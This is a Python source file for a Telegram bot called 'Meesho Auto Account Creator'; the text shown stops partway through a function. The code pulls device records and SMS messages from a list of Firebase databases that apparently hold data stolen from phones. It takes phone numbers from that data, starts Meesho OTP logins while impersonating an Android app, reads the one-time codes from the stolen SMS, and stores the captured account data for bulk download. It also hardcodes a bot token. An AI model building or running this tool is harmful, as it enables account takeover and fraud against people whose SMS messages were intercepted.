"""
MEESHO AUTO ACCOUNT CREATOR — v2 (Premium Button UI)
=====================================================
Core Meesho + OTPLESS + Firebase extraction logic from messhoxt_1.py
is preserved as-is. On top of that:

  • Full colourful button driven UI (sell.py style)
  • Every screen has 🔙 Back and 🏠 Home — never restart the bot
  • SQLite storage of every extracted account JSON with firebase source
  • Number-wise paginated viewer + per-number detail + download .json
  • Download ALL as ZIP + search by number
  • Firebase manager (add / enable / disable / remove / test)
  • Live auto-refreshing status screen (shows active firebase, current
    number, counts, speed, uptime etc.) with manual 🔄 refresh
  • Commands AND buttons both work for admin

Terminal logs behave exactly like v1.

Install:
    pip install -U aiogram curl_cffi aiohttp cryptography aiosqlite

Run:
    python messhoxt_v2.py
"""

import json
import sys
import uuid
import time
import base64
import secrets
import os
import re
import io
import zipfile
import asyncio
import logging
import random
import traceback
import sqlite3
from datetime import datetime, timezone
from collections import Counter
from typing import Any, Optional, Dict, List, Set, Tuple

from curl_cffi import requests as cffi_requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import aiohttp

from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile, FSInputFile,
)

# =========================================================
# ⚙️ CONFIG
# =========================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "8684835985:AAFH7sihUG_8eKXevqwEghVrjrAk_FNzONs")
ADMIN_IDS = [int(x) for x in os.getenv("ADMIN_IDS", "8693300983").split(",") if x.strip().isdigit()]

BOT_VERSION = "2.0 Premium"
DB_PATH     = os.getenv("DB_PATH", "meesho_data.db")
FB_LIST_FILE = "firebase_list.json"
TXT_TEMP_DIR = "txt_queue"
USER_DB_FILE = "meesho_users.json"
os.makedirs(TXT_TEMP_DIR, exist_ok=True)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s"
)
logger = logging.getLogger(__name__)

# --- Meesho / OTPLESS Constants ---
MEESHO_API = "https://prod.meeshoapi.com/api"
MEESHO_AUTH = "32c4d8137cn9eb493a1921f203173080"
ANON_XO = ("eyJ0eXBlIjoiY29tcG9zaXRlIn0=.eyJqd3QiOiJleUpoYkdjaU9pSklVekkxTmlJc0ltaDBkSEJ6"
           "T2k4dmJXVmxjMmh2TG1OdmJTOXBjMjlmWTI5MWJuUnllVjlqYjJSbElqb2lTVTRpTENKb2RIUndjem92"
           "TDIxbFpYTm9ieTVqYjIwdmRtVnljMmx2YmlJNklqRWlMQ0owZVhBaU9pSktWMVFpZlEuZXlKbGVIQWlP"
           "akU1TkRVek16STVOemdzSW1oMGRIQnpPaTh2YldWbGMyaHZMbU52YlM5aGJtOXVlVzF2ZFhOZmRYTmxj"
           "bDlwWkNJNkltTTVZbUk0WVRVekxUSXhaVE10TkRkallTMWlOamMwTFdGalpURXpOekZtWVRVM01TSXNJ"
           "bWgwZEhCek9pOHZiV1ZsYzJodkxtTnZiUzlwYm5OMFlXNWpaVjlwWkNJNkltUTNNVGc1TW1OaFlUZ3la"
           "alE1TlRFNVpqUmhNek5oTUdVd1lqZzNaamN3SWl3aWFXRjBJam94TnpnM05qVXlPVGM0ZlEuLUN6TXkt"
           "TEJ2VHpGV042VlROMDNKdzItLXhiX0lqSU9VZmpJRTk4eWlQUSIsInhvIjoiIn0=")

MEESHO_RSA_PUBKEY_B64 = ("MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAslmrLKGRzVnAtii3o89yI33FXZoRfBJ"
                         "V89PaCTp9Mxu7FgAaAOtaOnB2xWGG2a6Rz6zRzKPilRdAsm5oBW8mm8Uzvt7mbf7c7pjfBrjNdnKji"
                         "/9/zM3fpjh364/GwG3OpyYngD49i09ySljA7Elh97Pp+QJH2z25Xv2eRSHJPizgQ8TE1bJkP9fd9J"
                         "cfpGFyeEJX1bUIbgRlfED2TpJKGeaEfZ9no5+i/rgCaIRO9t86UqgeVJyCyJLnUkrU/ARPj9q/Aij"
                         "JV9kvyPT137UQLO+Cl6nZYOglqGcPnRbGiW6WM7imkSxR2XBn6N4ojf49nJOwnN826hkdH5JaPJ1p"
                         "AQIDAQAB")

OTPLESS_APP_ID = "XN07RN1IQC548C9YK5I4"
OTPLESS_PACKAGE = "com.meesho.supply"
OTPLESS_LOGIN_URI = "otpless.xn07rn1iqc548c9yk5i4://otpless"
OTPLESS_OTP_HASH = "oBcOM6bXKNc"
OTPLESS_APP_SIGNATURE = "oBcOM6bXKNcqouiPFcR1ur60Z6myTuVIDNSNWuKOlzU"
OTPLESS_UA = "okhttp/4.9.0"
OTPLESS_ORIGIN = "https://otpless.com"

DEVICE_INFO = {
    "platform": "android", "vendor": "motorola", "browser": "", "connection": "",
    "language": "en-IN", "cookieEnabled": "", "screenWidth": 1080, "screenHeight": 2225,
    "userAgent": "Dalvik/2.1.0 (Linux; U; Android 12; moto g(60) Build/S2RI32.32-20-9-9-2) otplesssdk",
    "timezoneOffset": 330, "cpuArchitecture": "aarch64",
}

KEY_CHARSET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*()-_=+"

# =========================================================
# 🔥 FIREBASE CONFIG
# =========================================================
FIREBASE_KEY = ""
OTP_TIMEOUT_SECONDS = 30
OTP_POLL_INTERVAL = 3
FB_REQUEST_TIMEOUT = 15
FB_RETRY_MAX = 2
FB_RETRY_BACKOFF = 1.5
FB_DEEP_SCAN_MAX_BYTES = 6 * 1024 * 1024
FB_CLIENTS_MAX_BYTES = 4 * 1024 * 1024
FB_MESSAGES_PER_CLIENT_LIMIT = 100
MAX_WORKERS_PER_USER = 3

_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number|no\.?|num)[\s:\-]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(?:Jio|JIO|Airtel|AIRTEL|Vi|VI|Vodafone|BSNL|JioFiber|SIM)\s+(?:Number|No\.?|Num)?\s*[:\-]?\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:your\s+)?(?:mobile|mob\.?|phone|contact|calling|whatsapp)\s+(?:no\.?|number|num)?\s*[:\-]\s*(?:\+?91[-\s]?)([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:Number|No\.?|Mob|Phone)\s*[:\-]\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
    re.compile(r'\b([6-9]\d{4}\s?\d{5})\b'),
]

MEESHO_OTP_PATTERNS = [
    r'\b(\d{6})\b',
    r'OTP[:\s]*(\d{6})',
    r'verification code[:\s]*(\d{6})',
    r'(\d{6})\s+is your OTP',
    r'your OTP is (\d{6})',
    r'login code[:\s]*(\d{6})',
    r'(\d{6})\s+is your verification code',
    r'Use (\d{6}) to verify',
    r'Here is your OTP[:\s]*(\d{6})',
    r'OTP for Meesho[:\s]*(\d{6})',
    r'Meesho[:\s]*(\d{6})',
]

# =========================================================
# 🛡 FB STATUS
# =========================================================
class FBStatus:
    SUCCESS = "SUCCESS"
    ACCESS_DENIED = "ACCESS_DENIED"
    NOT_FOUND = "NOT_FOUND"
    TIMEOUT = "TIMEOUT"
    CONNECTION_ERROR = "CONNECTION_ERROR"
    INVALID_JSON = "INVALID_JSON"
    EMPTY_DATA = "EMPTY_DATA"
    INVALID_STRUCTURE = "INVALID_STRUCTURE"
    HTTP_ERROR = "HTTP_ERROR"
    TOO_LARGE = "TOO_LARGE"
    OTHER_ERROR = "OTHER_ERROR"

# =========================================================

# 🎨 COLOURED BUTTONS (sell.py style) — Telegram button style: primary=blue, success=green, danger=red
def _auto_style(text, cb):
    t=(text or "").lower(); c=(cb or "").lower()
    if any(k in t for k in ("cancel","remove","delete","close","stop","❌","⏹","🗑","clear")): return "danger"
    if any(k in t for k in ("download","zip","add","test","refresh","✅","📥","📦","➕","🔄","start","▶️")): return "success"
    if c=="noop": return None
    return "primary"

def B(text, callback_data=None, style="auto", **kw):
    if style=="auto": style=_auto_style(text, callback_data)
    if callback_data is not None: kw["callback_data"]=callback_data
    if style: kw["style"]=style
    try:
        return InlineKeyboardButton(text=text, **kw)
    except Exception:
        kw.pop("style",None); return InlineKeyboardButton(text=text, **kw)

# 🎨 UI HELPERS — colourful premium style
# =========================================================
BAR = "━━━━━━━━━━━━━━━━━━━━━━━━"
DOT = "•"

def banner(title: str, emoji: str = "✨") -> str:
    return (
        f"{emoji} <b>{title}</b> {emoji}\n"
        f"<code>{BAR}</code>\n"
    )

def footer_tip(txt: str) -> str:
    return f"\n<code>{BAR}</code>\n💡 <i>{txt}</i>"

def fmt_duration(sec: float) -> str:
    sec = int(sec)
    h, r = divmod(sec, 3600)
    m, s = divmod(r, 60)
    if h: return f"{h}h {m}m {s}s"
    if m: return f"{m}m {s}s"
    return f"{s}s"

def human_phone(p: str) -> str:
    if not p: return "—"
    return f"+91 {p[:5]} {p[5:]}" if len(p) == 10 else p

# =========================================================
# 💾 SQLITE DB — stored JSONs
# =========================================================
def _db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def db_init():
    with _db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS numbers(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            phone TEXT NOT NULL,
            firebase_source TEXT,
            device_name TEXT,
            otp TEXT,
            user_id TEXT,
            is_new INTEGER DEFAULT 0,
            json_blob TEXT NOT NULL,
            created_at INTEGER NOT NULL,
            owner_tg INTEGER
        )""")
        c.execute("CREATE INDEX IF NOT EXISTS idx_phone ON numbers(phone)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_fb ON numbers(firebase_source)")
        # v2: track why a phone was processed so skipped-order phones can be retried
        try:
            c.execute("ALTER TABLE numbers ADD COLUMN status TEXT DEFAULT 'saved'")
        except sqlite3.OperationalError:
            pass
        c.commit()

def db_insert(phone, fb_source, device_name, otp, user_id, is_new, blob, owner_tg, status='saved'):
    with _db() as c:
        c.execute(
            "INSERT INTO numbers(phone,firebase_source,device_name,otp,user_id,is_new,json_blob,created_at,owner_tg,status)"
            " VALUES(?,?,?,?,?,?,?,?,?,?)",
            (phone, fb_source, device_name, otp, str(user_id or ""), 1 if is_new else 0,
             json.dumps(blob, ensure_ascii=False), int(time.time()), owner_tg, status)
        )
        c.commit()

def db_count() -> int:
    with _db() as c:
        return c.execute("SELECT COUNT(*) FROM numbers").fetchone()[0]

def db_list(offset=0, limit=10, search: Optional[str] = None):
    with _db() as c:
        if search:
            rows = c.execute(
                "SELECT id,phone,firebase_source,created_at,is_new FROM numbers "
                "WHERE phone LIKE ? ORDER BY id DESC LIMIT ? OFFSET ?",
                (f"%{search}%", limit, offset)
            ).fetchall()
            total = c.execute("SELECT COUNT(*) FROM numbers WHERE phone LIKE ?", (f"%{search}%",)).fetchone()[0]
        else:
            rows = c.execute(
                "SELECT id,phone,firebase_source,created_at,is_new FROM numbers "
                "ORDER BY id DESC LIMIT ? OFFSET ?",
                (limit, offset)
            ).fetchall()
            total = db_count()
        return rows, total

def db_get(nid: int):
    with _db() as c:
        return c.execute("SELECT * FROM numbers WHERE id=?", (nid,)).fetchone()

def db_delete(nid: int):
    with _db() as c:
        c.execute("DELETE FROM numbers WHERE id=?", (nid,))
        c.commit()

def db_all_blobs(filter_new=None):
    with _db() as c:
        if filter_new is True:
            return c.execute("SELECT phone,json_blob,is_new FROM numbers WHERE is_new=1 ORDER BY id DESC").fetchall()
        elif filter_new is False:
            return c.execute("SELECT phone,json_blob,is_new FROM numbers WHERE is_new=0 ORDER BY id DESC").fetchall()
        return c.execute("SELECT phone,json_blob,is_new FROM numbers ORDER BY id DESC").fetchall()

def db_phone_exists(phone: str) -> bool:
    # Only treat 'saved' (zero-order) phones as duplicates; skipped/failed can be retried
    with _db() as c:
        row = c.execute(
            "SELECT 1 FROM numbers WHERE phone=? AND COALESCE(status,'saved')='saved' LIMIT 1",
            (phone,)
        ).fetchone()
        return row is not None

# =========================================================
# 🔥 FIREBASE LIST (saved sources)
# =========================================================
def fb_list_load() -> List[Dict[str, Any]]:
    try:
        if os.path.exists(FB_LIST_FILE):
            with open(FB_LIST_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception:
        pass
    return []

def fb_list_save(data):
    try:
        with open(FB_LIST_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        logger.error(f"fb_list_save: {e}")

def fb_list_add(url: str):
    data = fb_list_load()
    if any(x["url"] == url for x in data):
        return False
    data.append({"url": url, "enabled": True, "added_at": int(time.time())})
    fb_list_save(data)
    return True

def fb_list_toggle(idx: int):
    data = fb_list_load()
    if 0 <= idx < len(data):
        data[idx]["enabled"] = not data[idx].get("enabled", True)
        fb_list_save(data)

def fb_list_remove(idx: int):
    data = fb_list_load()
    if 0 <= idx < len(data):
        data.pop(idx)
        fb_list_save(data)

def fb_list_clear_all():
    fb_list_save([])

# =========================================================
# 🔧 FIREBASE HELPERS (unchanged core)
# =========================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if "?s=" in u:
            try:
                s = u.split("?s=")[1].split("&")[0]
                s += "=" * ((4 - len(s) % 4) % 4)
                decoded = base64.b64decode(s).decode("utf-8", errors="ignore")
                if decoded.startswith("{"):
                    j = json.loads(decoded)
                    u = j.get("url") or j.get("firebase") or u
                else:
                    u = decoded.split("|")[0].strip()
            except Exception as e:
                logger.warning(f"[FB] decode ?s= failed: {e}")
                return None
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.strip().rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception as e:
        logger.error(f"[FB] normalize failed: {e}")
        return None

def fb_short_name(url: str) -> str:
    try:
        h = url.split("://", 1)[-1]
        return h.split(".", 1)[0]
    except Exception:
        return url[:20]

def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    try:
        base = base_url.strip().rstrip("/")
        p = (path or "").strip().strip("/")
        q = (query or "").strip().lstrip("?")
        url = f"{base}/.json" if not p else f"{base}/{p}/.json"
        if q:
            url += f"?{q}"
        return url
    except Exception:
        return f"{base_url.rstrip('/')}/.json"

async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_DEEP_SCAN_MAX_BYTES, retries=FB_RETRY_MAX):
    started = time.time()
    last_err = ""
    attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, FBStatus.TOO_LARGE, "HTTP 413", time.time() - started
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, FBStatus.TOO_LARGE, f"CL {cl} > {max_bytes}", time.time() - started
                body_bytes = b""
                try:
                    async for chunk in resp.content.iter_chunked(8192):
                        body_bytes += chunk
                        if len(body_bytes) > max_bytes:
                            return None, FBStatus.TOO_LARGE, f"response > {max_bytes}", time.time() - started
                except Exception as e:
                    return None, FBStatus.CONNECTION_ERROR, f"read body: {e}", time.time() - started
                text = body_bytes.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, FBStatus.ACCESS_DENIED, f"HTTP {status}", time.time() - started
                if status == 404:
                    return None, FBStatus.NOT_FOUND, "HTTP 404", time.time() - started
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt <= retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, FBStatus.TIMEOUT, last_err, time.time() - started
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt <= retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, FBStatus.HTTP_ERROR, last_err, time.time() - started
                if status >= 400:
                    return None, FBStatus.HTTP_ERROR, f"HTTP {status}", time.time() - started
                if not text or text == "null":
                    return None, FBStatus.EMPTY_DATA, "null/empty", time.time() - started
                try:
                    data = json.loads(text)
                except json.JSONDecodeError as e:
                    return None, FBStatus.INVALID_JSON, f"json: {e}", time.time() - started
                if data is None:
                    return None, FBStatus.EMPTY_DATA, "null data", time.time() - started
                if not isinstance(data, (dict, list, str, int, float, bool)):
                    return None, FBStatus.INVALID_STRUCTURE, f"type {type(data).__name__}", time.time() - started
                return data, FBStatus.SUCCESS, "", time.time() - started
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, FBStatus.TIMEOUT, last_err, time.time() - started
        except aiohttp.ClientConnectorError as e:
            return None, FBStatus.CONNECTION_ERROR, f"connector: {e}", time.time() - started
        except aiohttp.ClientSSLError as e:
            return None, FBStatus.CONNECTION_ERROR, f"ssl: {e}", time.time() - started
        except aiohttp.ClientError as e:
            last_err = f"client: {e}"
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, FBStatus.CONNECTION_ERROR, last_err, time.time() - started
        except (KeyError, TypeError, ValueError) as e:
            return None, FBStatus.INVALID_STRUCTURE, f"{type(e).__name__}: {e}", time.time() - started
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"[FB] unexpected: {e}")
            return None, FBStatus.OTHER_ERROR, f"{type(e).__name__}: {e}", time.time() - started
    return None, FBStatus.OTHER_ERROR, last_err or "retries exhausted", time.time() - started

# ----- phone + otp extractors -----
def _is_online(info: dict) -> bool:
    # Accept truthy variants: True, "true", "online", 1, "1", or active==True
    if not isinstance(info, dict):
        return False
    st = info.get("status")
    if st is True or st == 1:
        return True
    if isinstance(st, str) and st.strip().lower() in ("true", "online", "1", "active", "yes"):
        return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True:
        return True
    return False

def _get_device_name(info: dict, client_id: str) -> str:
    if not isinstance(info, dict):
        return client_id
    for key in ("modelName", "model", "deviceName"):
        val = info.get(key)
        if val and str(val).strip() and str(val) != "-":
            return str(val).strip()
    return client_id

def _get_mob_nos(info: dict) -> List[str]:
    phones = []
    if not isinstance(info, dict):
        return phones
    raw_fields = [
        info.get("mobNo"), info.get("mob_no"), info.get("mobile"),
        info.get("phoneNumber"), info.get("phone"), info.get("altPhone"),
        info.get("number"), info.get("contact"),
        info.get("mobile_number"), info.get("mobileNo"), info.get("mobileNumber"),
        info.get("msisdn"), info.get("sim1"), info.get("sim2"),
        info.get("sim1Number"), info.get("sim2Number"),
    ]
    # nested sim_info: [{number: ...}, ...]
    for key in ("sim_info", "simInfo", "sims"):
        node = info.get(key)
        if isinstance(node, list):
            for item in node:
                if isinstance(item, dict):
                    for k in ("number", "phone", "mobile", "msisdn"):
                        if item.get(k):
                            raw_fields.append(item.get(k))
        elif isinstance(node, dict):
            for item in node.values():
                if isinstance(item, dict):
                    for k in ("number", "phone", "mobile", "msisdn"):
                        if item.get(k):
                            raw_fields.append(item.get(k))
    for raw in raw_fields:
        if raw:
            digits = re.sub(r"\D", "", str(raw))
            if len(digits) == 12 and digits.startswith("91"):
                digits = digits[2:]
            elif len(digits) == 11 and digits.startswith("0"):
                digits = digits[1:]
            if len(digits) == 10 and digits[0] in "6789":
                if digits not in phones:
                    phones.append(digits)
    return phones

def extract_phones_from_messages(device_messages: Any) -> List[str]:
    found_phones = []
    try:
        if not isinstance(device_messages, dict):
            return found_phones
        for msg in device_messages.values():
            if not isinstance(msg, dict):
                continue
            text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
            for pattern in _PHONE_PATTERNS:
                for number in pattern.findall(text):
                    digits = re.sub(r'[^0-9]', '', number)
                    if len(digits) == 10 and digits[0] in '6789':
                        if digits not in found_phones:
                            found_phones.append(digits)
                    elif len(digits) == 12 and digits.startswith('91') and digits[2] in '6789':
                        clean_d = digits[2:]
                        if clean_d not in found_phones:
                            found_phones.append(clean_d)
    except Exception:
        pass
    return found_phones

def extract_otp_from_messages(device_messages: Any, trigger_time_ms: int) -> Optional[str]:
    try:
        if not isinstance(device_messages, dict):
            return None
        for msg_id in reversed(list(device_messages.keys())):
            msg_data = device_messages[msg_id]
            if not isinstance(msg_data, dict):
                continue
            try:
                msg_timestamp = int(msg_id)
                if msg_timestamp < (trigger_time_ms - 600000):
                    continue
            except ValueError:
                pass
            body = str(msg_data.get("body") or msg_data.get("message") or msg_data.get("text") or "")
            sender = str(msg_data.get("sender", "")).upper()
            body_upper = body.upper()
            
            # Requirement 1: Strictly 6-digit OTP and must contain "MEESHO" keyword
            # Requirement 1: Strictly 6-digit OTP and must contain Meesho-like keyword
            # Note: real sender IDs use single-E "MESHO" (VM-MESHOP, BW-MSHOAP, JD-MESHOP)
            is_meesho = (
                "MEESHO" in sender or "MEESHO" in body_upper or
                "MESHO"  in sender or "MESHO"  in body_upper or   # single-E variant
                "MSHOAP" in sender or "MSHOAP" in body_upper or
                "MSH"    in sender
            )
            if not is_meesho:
                continue

                
            for pattern in MEESHO_OTP_PATTERNS:
                match = re.search(pattern, body, re.IGNORECASE)
                if match:
                    otp = match.group(1)
                    if len(otp) == 6 and otp.isdigit():
                        return otp
            match = re.search(r'\b(\d{6})\b', body)
            if match:
                otp = match.group(1)
                if otp.isdigit():
                    return otp
        return None
    except Exception:
        return None

async def fetch_online_devices(fb_url: str) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        clients_data = None
        messages_node = {}
        root_url = build_fb_endpoint(fb_url, "")
        data, status, err, _ = await fb_get_json(session, root_url, max_bytes=FB_DEEP_SCAN_MAX_BYTES)
        if status == FBStatus.SUCCESS and isinstance(data, dict):
            clients_node = data.get("clients") if isinstance(data.get("clients"), dict) else data.get("devices")
            messages_node = data.get("messages") if isinstance(data.get("messages"), dict) else {}
            if isinstance(clients_node, dict):
                clients_data = clients_node
                logger.info(f"[FB] Root scan OK — {len(clients_data)} clients")
        if clients_data is None:
            clients_url = build_fb_endpoint(fb_url, "clients")
            c_data, c_status, c_err, _ = await fb_get_json(session, clients_url, max_bytes=FB_CLIENTS_MAX_BYTES)
            if c_status == FBStatus.SUCCESS and isinstance(c_data, dict):
                clients_data = c_data
                logger.info(f"[FB] clients.json OK — {len(clients_data)} clients")
            else:
                logger.warning(f"[FB] clients.json failed: {c_status} {c_err}")
                return {}
        if not clients_data:
            return {}
        online_devices: Dict[str, dict] = {}
        online_clients = []
        for cid, info in clients_data.items():
            if not isinstance(info, dict):
                continue
            if _is_online(info):
                online_clients.append((cid, info))
        logger.info(f"[FB] Online (status=true): {len(online_clients)}")

        async def _process(cid: str, info: dict):
            name = _get_device_name(info, cid)
            phones = _get_mob_nos(info)
            msgs = {}
            m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
            if not isinstance(m_data, dict):
                q = f'orderBy="$key"&limitToLast={FB_MESSAGES_PER_CLIENT_LIMIT}'
                if FIREBASE_KEY:
                    q += f'&auth={FIREBASE_KEY}'
                msg_url = build_fb_endpoint(fb_url, f"messages/{cid}", query=q)
                fetched, m_status, _, _ = await fb_get_json(
                    session, msg_url, max_bytes=FB_CLIENTS_MAX_BYTES, retries=1
                )
                if m_status == FBStatus.SUCCESS and isinstance(fetched, dict):
                    m_data = fetched
            if isinstance(m_data, dict) and m_data:
                msgs = m_data
                msg_phones = extract_phones_from_messages(m_data)
                for mp in msg_phones:
                    if mp not in phones:
                        phones.append(mp)
            # v2: deeper fallback — if still no phone, pull a bigger messages window
            if not phones:
                q2 = 'orderBy="$key"&limitToLast=200'
                if FIREBASE_KEY:
                    q2 += f'&auth={FIREBASE_KEY}'
                msg_url2 = build_fb_endpoint(fb_url, f"messages/{cid}", query=q2)
                fetched2, m_status2, _, _ = await fb_get_json(
                    session, msg_url2, max_bytes=FB_CLIENTS_MAX_BYTES, retries=1
                )
                if m_status2 == FBStatus.SUCCESS and isinstance(fetched2, dict) and fetched2:
                    msgs = fetched2
                    for mp in extract_phones_from_messages(fetched2):
                        if mp not in phones:
                            phones.append(mp)
            if not phones:
                logger.warning(f"[NO-PHONE] client={cid} name={name}")
            return cid, {"data": info, "phones": phones, "name": name, "messages": msgs}

        sem = asyncio.Semaphore(20)
        async def _bounded(cid, info):
            async with sem:
                return await _process(cid, info)

        tasks = [asyncio.create_task(_bounded(cid, info)) for cid, info in online_clients]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, Exception) or r is None:
                continue
            cid, payload = r
            online_devices[cid] = payload
        return online_devices
    except Exception as e:
        logger.error(f"fetch_online_devices error: {e}\n{traceback.format_exc()}")
        return {}
    finally:
        try:
            await session.close()
        except Exception:
            pass

async def poll_meesho_otp(fb_url: str, device_id: str, trigger_time_ms: int,
                          timeout=OTP_TIMEOUT_SECONDS, is_cancelled=None) -> Optional[str]:
    logger.info(f"[*] Polling Meesho OTP (device={device_id[:8]}..., timeout={timeout}s)")
    start = time.time()
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        while time.time() - start < timeout:
            if is_cancelled and is_cancelled():
                return None
            try:
                q = f'orderBy="$key"&limitToLast={FB_MESSAGES_PER_CLIENT_LIMIT}'
                if FIREBASE_KEY:
                    q += f'&auth={FIREBASE_KEY}'
                url = build_fb_endpoint(fb_url, f"messages/{device_id}", query=q)
                data, status, _, _ = await fb_get_json(session, url, retries=0, max_bytes=FB_CLIENTS_MAX_BYTES)
                if status == FBStatus.SUCCESS and isinstance(data, dict):
                    otp = extract_otp_from_messages(data, trigger_time_ms)
                    if otp:
                        logger.info(f"  [+] OTP received: {otp}")
                        return otp
            except Exception as e:
                logger.error(f"Polling error: {e}")
            await asyncio.sleep(OTP_POLL_INTERVAL)
        return None
    finally:
        try:
            await session.close()
        except Exception:
            pass

# =========================================================
# 📱 MEESHO OTP + LOGIN
# =========================================================
def _ts_id():
    return f"{uuid.uuid4()}-{int(time.time() * 1000)}"

def _gen_key():
    return "".join(secrets.choice(KEY_CHARSET) for _ in range(16))

def _aes_gcm_encrypt(plaintext, key):
    iv = os.urandom(12)
    ct = AESGCM(key[:16].encode()).encrypt(iv, plaintext, None)
    return base64.b64encode(iv + ct).decode("ascii")

def _rsa_encrypt(data):
    pub = serialization.load_der_public_key(base64.b64decode(MEESHO_RSA_PUBKEY_B64))
    return base64.b64encode(pub.encrypt(data.encode(), padding.PKCS1v15())).decode("ascii")

def _build_intent_body(phone, ts_id, in_id):
    ga_id = str(uuid.uuid4())
    app_info = {
        "platform": "android", "manufacturer": "motorola", "androidVersion": "31",
        "packageName": OTPLESS_PACKAGE, "model": "moto g(60)",
        "appSignature": OTPLESS_APP_SIGNATURE,
        "hasTelegram": "true", "hasMiChat": "false", "hasLine": "false",
        "hasDiscord": "false", "hasSlack": "false", "hasViber": "false",
        "hasSignal": "false", "hasBotim": "false", "hasTrueCaller": "false",
        "hasWhatsapp": "false", "sdkVersion": "1.3.3",
        "inId": in_id, "tsId": ts_id,
        "isSilentAuthSupported": "true", "isWebAuthnSupported": "true",
        "isCellularDataEnabled": "false",
        "secureDetail": {"simDetail": {"currentTransportType": "WiFi", "isSimInserted": "false"}},
    }
    device_id_info = {
        "androidId": "aa5e8c37ca4077f7",
        "mediaId": "044507f8402972db73de4f938b76584c89336763bec73f4a9f97b3e36136862f",
        "gaid": ga_id,
    }
    metadata = json.dumps({
        "appInfo": json.dumps(app_info),
        "deviceInfo": json.dumps(DEVICE_INFO),
        "deviceIdInfo": json.dumps(device_id_info),
    })
    return {
        "selectedCountryCode": "+91", "mobile": f"91{phone}",
        "silentAuthEnabled": False, "hasWhatsapp": "false",
        "deliveryChannel": "SMS", "metadata": metadata,
        "triggerWebauthn": False,
        "telephonyInfo": {"isMobileDataOn": False, "hasReadPhoneStatePermission": False, "all": [{}]},
        "clientMetaData": json.dumps({"tid": secrets.token_urlsafe(12)[:16]}),
        "asId": "", "isViSnaWhitelisted": True, "isAirtelSnaWhitelisted": True,
        "isAutoIntent": True, "origin": "https://otpless.com", "version": "V4",
        "tsId": ts_id, "inId": in_id, "deviceInfo": json.dumps(DEVICE_INFO),
        "loginUri": OTPLESS_LOGIN_URI, "appId": OTPLESS_APP_ID,
        "isHeadless": True, "packageName": OTPLESS_PACKAGE, "package": OTPLESS_PACKAGE,
        "otpHash": OTPLESS_OTP_HASH, "platform": "HEADLESS",
    }

def send_meesho_otp(phone):
    ts_id, in_id = _ts_id(), _ts_id()
    session = cffi_requests.Session(impersonate="chrome120")
    headers = {"user-agent": OTPLESS_UA}
    state_resp = session.get(
        "https://user-auth.otpless.app/v2/state",
        params={
            "origin": OTPLESS_ORIGIN, "version": "V3", "tsId": ts_id, "inId": in_id,
            "isHeadless": "true", "platform": "android", "isLoginPage": "false",
            "packageName": OTPLESS_PACKAGE, "package": OTPLESS_PACKAGE,
            "appId": OTPLESS_APP_ID, "loginUri": OTPLESS_LOGIN_URI,
            "deviceInfo": json.dumps(DEVICE_INFO),
        },
        headers=headers, timeout=15,
    )
